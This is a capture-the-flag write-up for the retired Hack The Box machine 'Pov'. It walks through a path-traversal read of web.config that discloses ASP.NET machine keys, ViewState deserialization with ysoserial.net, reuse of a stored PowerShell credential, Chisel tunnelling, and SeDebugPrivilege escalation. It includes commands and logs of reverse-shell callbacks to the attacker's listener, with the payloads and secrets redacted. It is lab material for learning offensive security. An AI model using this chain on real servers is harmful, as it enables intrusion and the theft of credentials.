---
title: "HTB Pov - Writeup"
date: 2026-12-02
summary: "ASP.NET file disclosure, ViewState deserialization, stored PowerShell credentials and SeDebugPrivilege."
category: "Hack The Box"
os: "Windows"
difficulty: "Medium"
tags: ["IIS", "ViewState", "Deserialization", "Windows Privileges"]
status: "retired"
draft: false
---

![Pov machine icon](../../images/pov/machine-icon.png)

## Enumeration

I started with a full TCP scan, then ran service and default script enumeration against the only open port.

```bash
nmap 10.129.230.183 -Pn -sV -p- -T 5
nmap 10.129.230.183 -Pn -sVC -p 80
```

```text
Nmap scan report for 10.129.230.183
Host is up (0.098s latency).
Not shown: 65534 filtered tcp ports (no-response)
PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 10.0
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

```text
PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: pov.htb
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

After adding `pov.htb` to `/etc/hosts`, I enumerated virtual hosts.

```bash
gobuster vhost -u http://pov.htb/ -w subdomains-top1million-20000.txt --append-domain
```

```text
<snip>
Starting gobuster in VHOST enumeration mode
===============================================================
dev.pov.htb Status: 302 [Size: 152] [--> http://dev.pov.htb/portfolio/]
Progress: 20000 / 20000 (100.00%)
===============================================================
Finished
```

Directory fuzzing did not reveal anything useful, so I moved to `dev.pov.htb`, which hosted Stephen Fitz's portfolio.

![Developer portfolio on dev.pov.htb](../../images/pov/01-portfolio.png)

I tested the contact form for XSS first, but the attempt did not work. The Download CV button was more interesting.

## Arbitrary file disclosure

Intercepting the CV download in Burp Suite showed an ASP.NET Web Forms request with a user-controlled `file` parameter.

```text
__EVENTTARGET          "download"
__EVENTARGUMENT        ""
__VIEWSTATE            "KCD8uG/qe0AYxZpnX27hFCpO3+M6e8i1nTkOTXSNZVJo0paJRWJC92mlUh6Vt0a2zEGB5MFGA73avWPAWIoH9lCENJc="
__VIEWSTATEGENERATOR   "8E0F0FA3"
__EVENTVALIDATION      "/GZ3L2QAUyd+dLWU02QJ6MWeUkWAD6FnUe60QwhgZsUf6pjCzAWjmNkrbuDFlyZOEhOU4GpEMNqqFv4fl/4fYYNjU4qFtiy1o+kUoY+hlgW1ibG7wCye1Q93PsGWNlxJdRVkdg=="
file                   "cv.pdf"
```

![Original CV download request and response](../../images/pov/02-download-request.png)

Since the application ran on IIS, I wanted to read `web.config`. My first attempts failed, which suggested either that the filename was checked for `cv.pdf` or that the application was removing traversal characters.

![Initial file read attempt returning a redirect](../../images/pov/03-file-read-attempt.png)

![Testing filename validation and traversal filtering](../../images/pov/04-filter-test.png)

The successful request confirmed that the filtering removed only part of the traversal sequence. The response contained `web.config` rather than the CV.

![Successful web.config disclosure with machine keys redacted](../../images/pov/05-web-config.png)

The configuration contained the ASP.NET machine keys:

```xml
<configuration>
  <system.web>
    <customErrors mode="On" defaultRedirect="default.aspx" />
    <httpRuntime targetFramework="4.5" />
    <machineKey decryption="AES" decryptionKey="<redacted>"
                validation="SHA1" validationKey="<redacted>" />
  </system.web>
  <snip>
</configuration>
```

## Initial access through ViewState deserialization

I researched ASP.NET ViewState deserialization after finding the validation and decryption keys, using [this article](https://swapneildash.medium.com/deep-dive-into-net-viewstate-deserialization-and-its-exploitation-54bf5b788817) as a reference. The validation key is used to protect ViewState integrity, and the decryption key is used when ViewState encryption is enabled. Exposing both undermines the trust placed in the serialized state.

Used ysoserial.net under Wine and used the `TypeConfuseDelegate` gadget. The application path was `/portfolio/default.aspx`, and its application root was `/`.

The original command string also failed because of single-quote handling. I saved the PowerShell script to a file and encoded it as UTF-16LE before Base64 encoding it.

```bash
cat revshell.ps1 | iconv -t UTF-16LE | base64 -w 0
```

```text
JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8A
<snip>
```

I used the generated state in the intercepted ASP.NET request. The serialized payload and machine-key values are omitted here. The test returned a shell as `pov\sfitz`.

![Initial shell as pov\sfitz](../../images/pov/06-sfitz-shell.png)

## Lateral movement to alaading

I found `connection.xml` in `C:\Users\sfitz\Documents`. The file contained a serialized PowerShell credential object.

```powershell
cat connection.xml
```

```xml
<Objs Version="1.1.0.1" xmlns="http://schemas.microsoft.com/powershell/2004/04">
  <Obj RefId="0">
    <TN RefId="0">
      <T>System.Management.Automation.PSCredential</T>
      <T>System.Object</T>
    </TN>
    <ToString>System.Management.Automation.PSCredential</ToString>
    <Props>
      <S N="UserName">alaading</S>
      <SS N="Password"><redacted></SS>
    </Props>
  </Obj>
</Objs>
```

Since the file was already a PSCredential object, I imported it and tested whether it worked in the current Windows user context. The credential was usable and the remote command returned `pov\alaading`. I could also recover the plaintext password from the imported object.

I reused the PowerShell script from the ViewState stage with a different callback port. This time the connection was running under `alaading`.

```text
listening on [any] 5555 ...
connect to [10.10.17.0] from (UNKNOWN) [10.129.230.183] 49680
PS C:\Users\alaading\Documents> whoami
pov\alaading
```

I obtained the user flag. we can also use RunasCs as an alternative for changing the user context.

## Privilege escalation

I checked the privileges available to the second user.

```powershell
whoami /all
```

```text
<snip>
PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                    State
============================= ============================== ========
SeDebugPrivilege              Debug programs                 Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

`SeDebugPrivilege` was enabled. I researched the `psgetsys.ps1` script from [decoder-it's psgetsystem project](https://github.com/decoder-it/psgetsystem), which uses parent process impersonation. I transferred the script and `nc.exe` to the lab host and checked the process list. The first attempt to obtain a privileged shell through the existing session did not work.

## Accessing internal WinRM

Port 5985 was not externally accessible in the initial scan. To rule out limitations of the initial session, I forwarded the internal WinRM service using Chisel. I made sure that the client and server versions matched and that the tunnel's transport port was different from the forwarded port.

```text
2026/09/24 14:40:44 client: Connecting to ws://10.10.17.0:8888
2026/09/24 14:40:45 client: Connected (Latency 73.1693ms)
```

I could now establish an Evil-WinRM session as `alaading` through the forwarded port. After importing the privilege escalation script in this session, I repeated the test using the process ID from that session. The callback succeeded:

```text
listening on [any] 9002 ...
connect to [10.10.17.0] from (UNKNOWN) [10.129.230.183] 49831
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.
PS C:\Windows\system32> whoami
whoami
nt authority\system
PS C:\Windows\system32>
```

This confirmed SYSTEM access.
